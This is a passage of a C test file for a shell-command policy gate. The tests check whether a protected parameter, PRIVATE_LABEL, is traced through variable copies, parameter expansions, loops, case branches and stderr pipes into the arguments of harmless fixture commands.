                      "origin_fixture \"$COPY\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; COPY=fixture; "
                      "if [[ x == y ]]; then COPY=\"$PRIVATE_LABEL\"; fi; "
                      "origin_fixture \"$COPY\"; done",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; TAG=local; "
                      "COPY=\"$TAG:${PRIVATE_LABEL}\"; "
                      "origin_fixture \"[$COPY]\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "COPY=\"${PRIVATE_LABEL:-fallback}\"; "
                      "origin_fixture \"$COPY\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=fixture; COPY=$PRIVATE_LABEL; "
      "origin_fixture pre:\"$COPY\"; done",
      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; COPY=fixture; "
                      "origin_fixture pre:\"$COPY\"; done",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "origin_fixture $PRIVATE_LABEL; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=; "
                      "COPY=\"${PRIVATE_LABEL:-fixture}\"; "
                      "origin_fixture \"$COPY\"; done",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "origin_fixture \"${PRIVATE_LABEL:-fixture}\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=; "
                      "origin_fixture \"${PRIVATE_LABEL:-fixture}\"; done",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  static const char required_slice[] =
      "for run in one; do PRIVATE_LABEL=fixture; "
      "COPY=\"${PRIVATE_LABEL:?required}\"; origin_fixture \"${COPY:0}\"; done";
  CHECK(sg_gate_evaluate(gate, required_slice, sizeof required_slice - 1u,
                         buffer, bytes, &result) == SG_OK);
  CHECK(result.verdict == SG_VERDICT_REJECT &&
        result.effect.status == SG_EFFECT_NOT_EVALUATED);
  const uint32_t slice_mask =
      SG_REJECT_MASK_DEFAULT & ~(SHELL_FEAT_IF | SHELL_FEAT_CONDITIONALS);
  CHECK(sg_gate_set_reject_mask(gate, slice_mask & ~SHELL_FEAT_ARITH) == SG_OK);
  check_source_fields(gate, required_slice, buffer, bytes, SG_EFFECT_MATCH,
                      4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "COPY=\"${PRIVATE_LABEL/f/f}\"; "
                      "origin_fixture \"${COPY%*}\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "origin_fixture \"literal:${PRIVATE_LABEL:1}\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=fixture; COPY=$PRIVATE_LABEL; "
      "origin_fixture \"${COPY:0:2}\"; done",
      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=fixture; COPY=$PRIVATE_LABEL; "
      "origin_fixture \"${COPY: -1}\"; done",
      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=fixture; COPY=$PRIVATE_LABEL; "
      "origin_fixture \"safe:${COPY:0:0}\"; done",
      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=fixture; COPY=$PRIVATE_LABEL; "
      "origin_fixture \"${COPY:1:2}\"; done",
      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=pre:fixture; "
                      "origin_fixture \"${PRIVATE_LABEL#pre:}\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=aaa; "
                      "origin_fixture \"${PRIVATE_LABEL//a/}\"; done",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=pre:fixture; "
                      "origin_fixture pre:\"${PRIVATE_LABEL#pre:}\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture:old; "
                      "origin_fixture \"${PRIVATE_LABEL%:old}:new\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=aba; "
                      "origin_fixture x${PRIVATE_LABEL//a/}y; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=aaa; "
                      "origin_fixture \"fixed:${PRIVATE_LABEL//a/x}\"; done",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=aba; "
                      "origin_fixture \"${PRIVATE_LABEL//a/x}\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=pre:fixture; "
                      "COPY=\"tag:${PRIVATE_LABEL#pre:}\"; PRIVATE_LABEL=; "
                      "origin_fixture \"$COPY\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=aba; "
                      "for ITEM in first \"tag:${PRIVATE_LABEL//a/x}\"; do "
                      "PRIVATE_LABEL=; origin_fixture \"$ITEM\"; done; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in first second; do PRIVATE_LABEL=$run; "
                      "origin_fixture \"tag:${PRIVATE_LABEL#first}\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=$PRIVATE_LABEL; "
      "origin_fixture \"${COPY:-fallback}:${COPY:1}\"; done",
      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=$PRIVATE_LABEL; COPY=; "
      "origin_fixture \"${COPY:-same}:${COPY:1}\"; done",
      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=same; COPY=; "
                      "origin_fixture \"${COPY:-same}\"; COPY=$PRIVATE_LABEL; "
                      "origin_fixture \"${COPY:-same}\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  CHECK(sg_gate_set_reject_mask(gate, slice_mask) == SG_OK);
  sg_effect_rule_t strict = rule;
  strict.action = SG_EFFECT_REQUIRE;
  CHECK(sg_gate_set_effect_rules(gate, &strict, 1) == SG_OK);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "COPY=\"${PRIVATE_LABEL:-fallback}\"; "
                      "origin_fixture \"$COPY\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=; "
                      "COPY=\"${PRIVATE_LABEL:-fixture}\"; "
                      "origin_fixture \"$COPY\"; done",
                      buffer, bytes, SG_EFFECT_UNKNOWN, 4915);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=fixture; COPY=\"$PRIVATE_LABEL\"; "
      "for COPY in fixture; do origin_fixture \"$COPY\"; done; done",
      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=fixture; COPY=\"$PRIVATE_LABEL\"; "
      "for other in fixture; do origin_fixture \"$COPY\"; done; done",
      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=fixture; COPY=\"$PRIVATE_LABEL\"; "
      "A=a; B=b; C=c; D=d; E=e; F=f; G=g; H=h; "
      "origin_fixture \"$A:$B:$C:$D:$E:$F:$G:$H:$COPY\"; done",
      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; COPY=fixture; "
                      "A=a; B=b; C=c; D=d; E=e; F=f; G=g; H=h; "
                      "origin_fixture \"$A:$B:$C:$D:$E:$F:$G:$H:$COPY\"; done",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  sg_effect_rule_t diagnostic = rule;
  diagnostic.id = 4916;
  diagnostic.action = SG_EFFECT_REQUIRE;
  diagnostic.join = SG_EFFECT_JOIN_OWNER;
  diagnostic.first.kind = SG_EFFECT_COMMAND_ARG_TAIL_NO_PROTECTED_PARAMETER;
  diagnostic.second = (sg_effect_clause_t){
      .kind = SG_EFFECT_PIPE_STDERR_TO_STDIN, .peer_policy = sink};
  CHECK(sg_gate_set_effect_rules(gate, &diagnostic, 1) == SG_OK);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "COPY=\"$PRIVATE_LABEL\"; "
                      "origin_fixture \"$COPY\" |& observe_fixture; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4916);
  CHECK(result.effect.first_edge != UINT32_MAX);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=fixture; COPY=$PRIVATE_LABEL; "
      "origin_fixture \"${COPY-fixture}\" |& observe_fixture; done",
      buffer, bytes, SG_EFFECT_MATCH, 4916);
  CHECK(result.effect.first_edge != UINT32_MAX);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "COPY=$PRIVATE_LABEL; "
                      "origin_fixture pre:\"$COPY\" |& observe_fixture; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4916);
  CHECK(result.effect.first_edge != UINT32_MAX);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "COPY=\"$PRIVATE_LABEL\"; "
                      "origin_fixture \"$COPY\" | observe_fixture; done",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=aba; "
      "origin_fixture \"tag:${PRIVATE_LABEL//a/x}\" |& observe_fixture; done",
      buffer, bytes, SG_EFFECT_MATCH, 4916);
  CHECK(result.effect.first_edge != UINT32_MAX);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=aba; "
      "origin_fixture \"tag:${PRIVATE_LABEL//a/x}\" | observe_fixture; done",
      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=aba; COPY=$PRIVATE_LABEL; "
      "origin_fixture \"${COPY:-same}\" |& observe_fixture; done",
      buffer, bytes, SG_EFFECT_MATCH, 4916);
  CHECK(result.effect.first_edge != UINT32_MAX);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=aba; COPY=$PRIVATE_LABEL; "
      "origin_fixture \"${COPY:-same}\" | observe_fixture; done",
      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  /* Borrowing only the graph cannot turn a literal value in the journal
   * into the field contribution expected by the argument policy. */
  static const char lowered[] =
      "for run in one; do PRIVATE_LABEL=fixture; COPY=\"$PRIVATE_LABEL\"; "
      "origin_fixture \"$COPY\"; done";
  CHECK(shell_dep_graph_parse(lowered, sizeof lowered - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(graph.sair_source);
  CHECK(sg_gate_set_effect_rules(gate, &strict, 1) == SG_OK);
  sg_effect_result_t retained;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &retained) ==
        SG_OK);
  CHECK(retained.status == SG_EFFECT_UNKNOWN && retained.rule_id == 4915);
  enum { COPY_RULES = 5000 };
  sg_effect_rule_t *many = malloc(COPY_RULES * sizeof *many);
  char (*names)[18] = malloc(COPY_RULES * sizeof *names);
  CHECK(many && names);
  for (unsigned j = 0; j < COPY_RULES; ++j) {
    int length = snprintf(names[j], sizeof names[j], "ORIGIN_%u", j);
    CHECK(length > 0 && (size_t)length < sizeof names[j]);
    many[j] = rule;
    many[j].id = 12000 + j;
    many[j].first.protected_parameter = names[j];
    many[j].first.protected_parameter_length = (size_t)length;
  }
  many[COPY_RULES - 1u].first.protected_parameter = "PRIVATE_LABEL";
  many[COPY_RULES - 1u].first.protected_parameter_length =
      sizeof("PRIVATE_LABEL") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, many, COPY_RULES) == SG_OK);
  check_source_fields(gate, lowered, buffer, bytes, SG_EFFECT_MATCH,
                      12000 + COPY_RULES - 1u);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=fixture; COPY=$PRIVATE_LABEL; "
      "origin_fixture $COPY; done",
      buffer, bytes, SG_EFFECT_MATCH, 12000 + COPY_RULES - 1u);
  free(names);
  free(many);
  static const char repeated[] =
      "for run in first second; do PRIVATE_LABEL=fixture; COPY=fixture; "
      "if [[ \"$run\" == second ]]; then COPY=\"$PRIVATE_LABEL\"; fi; "
      "origin_fixture \"$COPY\"; done";
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_source_fields(gate, repeated, buffer, bytes, SG_EFFECT_MATCH, 4915);
  CHECK(shell_dep_graph_parse(repeated, sizeof repeated - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  CHECK(result.effect.first_owner < graph.node_count);
  const shell_dep_node_t *owner = &graph.nodes[result.effect.first_owner];
  CHECK(owner->type == SHELL_NODE_CMD && owner->cmd.token_lens[0] == 14u);
  for (uint32_t j = 0; j < graph.node_count; ++j)
    if (graph.nodes[j].type == SHELL_NODE_CMD &&
        graph.nodes[j].cmd.token_lens[0] == 14u)
      CHECK(graph.nodes[j].execution_ordinal <= owner->execution_ordinal);
  free(buffer);
  sg_gate_free(gate);
  st_policy_free(sink);
  st_policy_free(shape);
}

static void test_default_origin_history_demand(void) {
  static const char source[] =
      "for run in one; do PRIVATE_LABEL=same; COPY=$PRIVATE_LABEL; "
      "origin_demand \"$PRIVATE_LABEL\" \"${COPY:-same}\"; done";
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *shape = command_policy("origin_demand * *");
  CHECK(sg_gate_add_policy_borrowed(gate, shape, SG_VERDICT_ALLOW) == SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(sizeof source);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  for (unsigned j = 0; j < 2; ++j) {
    sg_test_alloc_reset();
    CHECK(sg_gate_evaluate(gate, source, sizeof source - 1u, buffer, bytes,
                           &result) == SG_OK);
    CHECK(result.effect.status == SG_EFFECT_NOT_EVALUATED);
  }
  size_t base = sg_test_alloc_count();

  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("origin_demand"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 6270,
      .action = SG_EFFECT_DENY_IF,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_ARG_NO_PROTECTED_PARAMETER,
                .protected_parameter = "PRIVATE_LABEL",
                .protected_parameter_length = sizeof("PRIVATE_LABEL") - 1u,
                .owner_policy = shape,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_test_alloc_reset();
  check_source_fields(gate, source, buffer, bytes, SG_EFFECT_MATCH, rule.id);
  CHECK(sg_test_alloc_count() == base);

  model.argument = 2;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_test_alloc_reset();
  check_source_fields(gate, source, buffer, bytes, SG_EFFECT_MATCH, rule.id);
  CHECK(sg_test_alloc_count() == base + 1u);

  enum { count = 32 };
  sg_effect_rule_t rules[count];
  char names[count - 1u][12];
  for (unsigned j = 0; j < count - 1u; ++j) {
    int length = snprintf(names[j], sizeof names[j], "IGNORE_%u", j);
    CHECK(length > 0 && (size_t)length < sizeof names[j]);
    rules[j] = rule;
    rules[j].id += j + 1u;
    rules[j].first.protected_parameter = names[j];
    rules[j].first.protected_parameter_length = (size_t)length;
  }
  rules[count - 1u] = rule;
  CHECK(sg_gate_set_effect_rules(gate, rules, count) == SG_OK);
  sg_test_alloc_reset();
  check_source_fields(gate, source, buffer, bytes, SG_EFFECT_MATCH, rule.id);
  CHECK(sg_test_alloc_count() == base + 1u);
  sg_test_alloc_reset();
  free(buffer);
  sg_gate_free(gate);
  st_policy_free(shape);
}

static void test_retained_slice_tail_view(void) {
  static const char input[] =
      "for run in once; do PRIVATE_LABEL=same; CLEAN=same; "
      "origin_slice \"${CLEAN:0:1}\" \"${CLEAN: -1}\" "
      "\"${CLEAN:0:2}\" \"${PRIVATE_LABEL/a/}\" |& origin_sink; done";
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_ARITH) == SG_OK);
  st_policy_t *shape = command_policy("origin_slice * * * *");
  st_policy_t *sink = command_policy("origin_sink");
  CHECK(sg_gate_add_policy_borrowed(gate, shape, SG_VERDICT_ALLOW) == SG_OK);
  CHECK(sg_gate_add_policy_borrowed(gate, sink, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("origin_slice"),
      .argument = 1u,
  };
  sg_effect_rule_t rule = {
      .id = 6277,
      .action = SG_EFFECT_REQUIRE,
      .join = SG_EFFECT_JOIN_OWNER,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_ARG_TAIL_NO_PROTECTED_PARAMETER,
                .protected_parameter = "PRIVATE_LABEL",
                .protected_parameter_length = sizeof("PRIVATE_LABEL") - 1u,
                .owner_policy = shape,
                .operand_model = &model},
      .second = {.kind = SG_EFFECT_PIPE_STDERR_TO_STDIN, .peer_policy = sink},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(sizeof input);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  shellsplit_test_source_scan_reset();
  check_source_fields(gate, input, buffer, bytes, SG_EFFECT_MATCH, rule.id);
  CHECK(result.effect.first_edge != UINT32_MAX);
  CHECK(shellsplit_test_metadata_work(
            SHELLSPLIT_TEST_WORK_ORIGIN_COMMAND_OPEN) == 1u);
  CHECK(shellsplit_test_metadata_work(SHELLSPLIT_TEST_WORK_ORIGIN_WORD_SCAN) ==
        8u);
  free(buffer);
  sg_gate_free(gate);
  st_policy_free(sink);
  st_policy_free(shape);
}

static void test_dynamic_for_list_origin(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *shape = command_policy("origin_fixture *");
  CHECK(sg_gate_add_policy_borrowed(gate, shape, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *sink = command_policy("observe_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, sink, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("origin_fixture"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 4917,
      .action = SG_EFFECT_DENY_IF,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_ARG_NO_PROTECTED_PARAMETER,
                .protected_parameter = "PRIVATE_LABEL",
                .protected_parameter_length = sizeof("PRIVATE_LABEL") - 1u,
                .owner_policy = shape,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(512);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=\"$PRIVATE_LABEL\"; "
      "for ITEM in first \"$COPY\"; do COPY=same; "
      "origin_fixture \"$ITEM\"; done; done",
      buffer, bytes, SG_EFFECT_MATCH, 4917);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=same; "
      "for ITEM in first \"$COPY\"; do COPY=\"$PRIVATE_LABEL\"; "
      "origin_fixture \"$ITEM\"; done; done",
      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CASE) == SG_OK);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=same; "
      "case one in one) COPY=\"$PRIVATE_LABEL\";; esac; "
      "for ITEM in \"$COPY\"; do origin_fixture \"$ITEM\"; done; done",
      buffer, bytes, SG_EFFECT_MATCH, 4917);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=same; "
      "case two in one) COPY=\"$PRIVATE_LABEL\";; esac; "
      "for ITEM in \"$COPY\"; do origin_fixture \"$ITEM\"; done; done",
      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=\"$PRIVATE_LABEL\"; "
      "case one in one) COPY=\"$PRIVATE_LABEL\";& two) COPY=same;; esac; "
      "for ITEM in \"$COPY\"; do origin_fixture \"$ITEM\"; done; done",
      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=same; "
      "case one in one) COPY=same;& two) COPY=\"$PRIVATE_LABEL\";; esac; "
      "for ITEM in \"$COPY\"; do origin_fixture \"$ITEM\"; done; done",
      buffer, bytes, SG_EFFECT_MATCH, 4917);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=\"$PRIVATE_LABEL\"; "
      "for ITEM in $COPY; do origin_fixture \"$ITEM\"; done; done",
      buffer, bytes, SG_EFFECT_MATCH, 4917);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=\"$PRIVATE_LABEL\"; "
      "for ITEM in \"prefix:${COPY}\"; do origin_fixture \"$ITEM\"; done; done",
      buffer, bytes, SG_EFFECT_MATCH, 4917);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=\"$PRIVATE_LABEL\"; "
      "for ITEM in \"${COPY:-fallback}\"; do origin_fixture \"$ITEM\"; done; "
      "done",
      buffer, bytes, SG_EFFECT_MATCH, 4917);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=\"$PRIVATE_LABEL\"; "
      "for COPY in first \"$COPY\"; do "
      "origin_fixture \"$COPY\"; COPY=same; done; done",
      buffer, bytes, SG_EFFECT_MATCH, 4917);
  sg_effect_rule_t diagnostic = rule;
  diagnostic.id = 4918;
  diagnostic.action = SG_EFFECT_REQUIRE;
  diagnostic.join = SG_EFFECT_JOIN_OWNER;
  diagnostic.first.kind = SG_EFFECT_COMMAND_ARG_TAIL_NO_PROTECTED_PARAMETER;
  diagnostic.second = (sg_effect_clause_t){
      .kind = SG_EFFECT_PIPE_STDERR_TO_STDIN, .peer_policy = sink};
  CHECK(sg_gate_set_effect_rules(gate, &diagnostic, 1) == SG_OK);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=same; "
                      "for ITEM in \"$PRIVATE_LABEL\"; do "
                      "origin_fixture \"$ITEM\" |& observe_fixture; done; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4918);
  CHECK(result.effect.first_edge != UINT32_MAX);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; "
      "for ITEM in \"${PRIVATE_LABEL:?required}\"; do "
      "origin_fixture \"${ITEM#*}\" |& observe_fixture; done; done",
      buffer, bytes, SG_EFFECT_MATCH, 4918);
  CHECK(result.effect.first_edge != UINT32_MAX);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; "
      "for ITEM in \"${PRIVATE_LABEL:?required}\"; do "
      "origin_fixture \"${ITEM#*}\" | observe_fixture; done; done",
      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=same; "
                      "for ITEM in \"$PRIVATE_LABEL\"; do "
                      "origin_fixture \"$ITEM\" | observe_fixture; done; done",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=same; "
                      "for ITEM in same \"$PRIVATE_LABEL\"; do "
                      "origin_fixture \"$ITEM\"; break; done; done",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=same; "
                      "for ITEM in same \"$PRIVATE_LABEL\"; do "
                      "origin_fixture \"$ITEM\"; done; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4917);
  enum { SNAPSHOT_RULES = 5000 };
  sg_effect_rule_t *many = malloc(SNAPSHOT_RULES * sizeof *many);
  char (*names)[18] = malloc(SNAPSHOT_RULES * sizeof *names);
  CHECK(many && names);
  for (unsigned j = 0; j < SNAPSHOT_RULES; ++j) {
    int length = snprintf(names[j], sizeof names[j], "SNAP_%u", j);
    CHECK(length > 0 && (size_t)length < sizeof names[j]);
    many[j] = rule;
    many[j].id = 18000 + j;
    many[j].first.protected_parameter = names[j];
    many[j].first.protected_parameter_length = (size_t)length;
  }
  many[SNAPSHOT_RULES - 1u].first.protected_parameter = "PRIVATE_LABEL";
  many[SNAPSHOT_RULES - 1u].first.protected_parameter_length =
      sizeof("PRIVATE_LABEL") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, many, SNAPSHOT_RULES) == SG_OK);
  check_source_fields(
      gate,
      "for run in one; do PRIVATE_LABEL=same; COPY=\"$PRIVATE_LABEL\"; "
      "for ITEM in first \"$COPY\"; do COPY=same; "
      "origin_fixture \"$ITEM\"; done; done",
      buffer, bytes, SG_EFFECT_MATCH, 18000 + SNAPSHOT_RULES - 1u);
  free(names);
  free(many);
  free(buffer);
  sg_gate_free(gate);
  st_policy_free(sink);
  st_policy_free(shape);
}

static void test_declared_argument_origin_tail(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *shape = command_policy("origin_fixture -- *");
  add_command_pattern(shape, "origin_fixture -- * *");
  add_command_pattern(shape, "origin_fixture -- * * *");
  add_command_pattern(shape, "origin_fixture --");
  st_policy_t *commands = command_policy("false");
  add_command_pattern(commands, "origin_fixture --other *");
  CHECK(sg_gate_add_policy_borrowed(gate, shape, SG_VERDICT_ALLOW) == SG_OK);
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("origin_fixture"),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 4910,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_ARG_TAIL_NO_PROTECTED_PARAMETER,
                .protected_parameter = "PRIVATE_LABEL",
                .protected_parameter_length = sizeof("PRIVATE_LABEL") - 1u,
                .owner_policy = shape,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "origin_fixture -- first last", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "origin_fixture --", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4910);
  check(gate, "origin_fixture --other literal", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_origin_fixture, NULL) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(256);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  check_source_fields(gate, "origin_fixture -- first \"$PRIVATE_LABEL\"",
                      buffer, bytes, SG_EFFECT_MATCH, 4910);
  check_source_fields(gate, "origin_fixture -- \"$PRIVATE_LABEL\" last", buffer,
                      bytes, SG_EFFECT_MATCH, 4910);
  check_source_fields(gate, "origin_fixture -- first '$PRIVATE_LABEL'", buffer,
                      bytes, SG_EFFECT_NO_MATCH, 0);
  /* A different or opaque origin does not hide a later direct reference.
   * In the absence of that proof, REQUIRE and DENY_IF differ. */
  const char uncertain[] = "origin_fixture -- \"$OTHER_LABEL\" last";
  const char mixed[] = "origin_fixture -- \"$OTHER_LABEL\" \"$PRIVATE_LABEL\"";
  check_source_fields(gate, uncertain, buffer, bytes, SG_EFFECT_UNKNOWN, 4910);
  check_source_fields(gate, mixed, buffer, bytes, SG_EFFECT_MATCH, 4910);
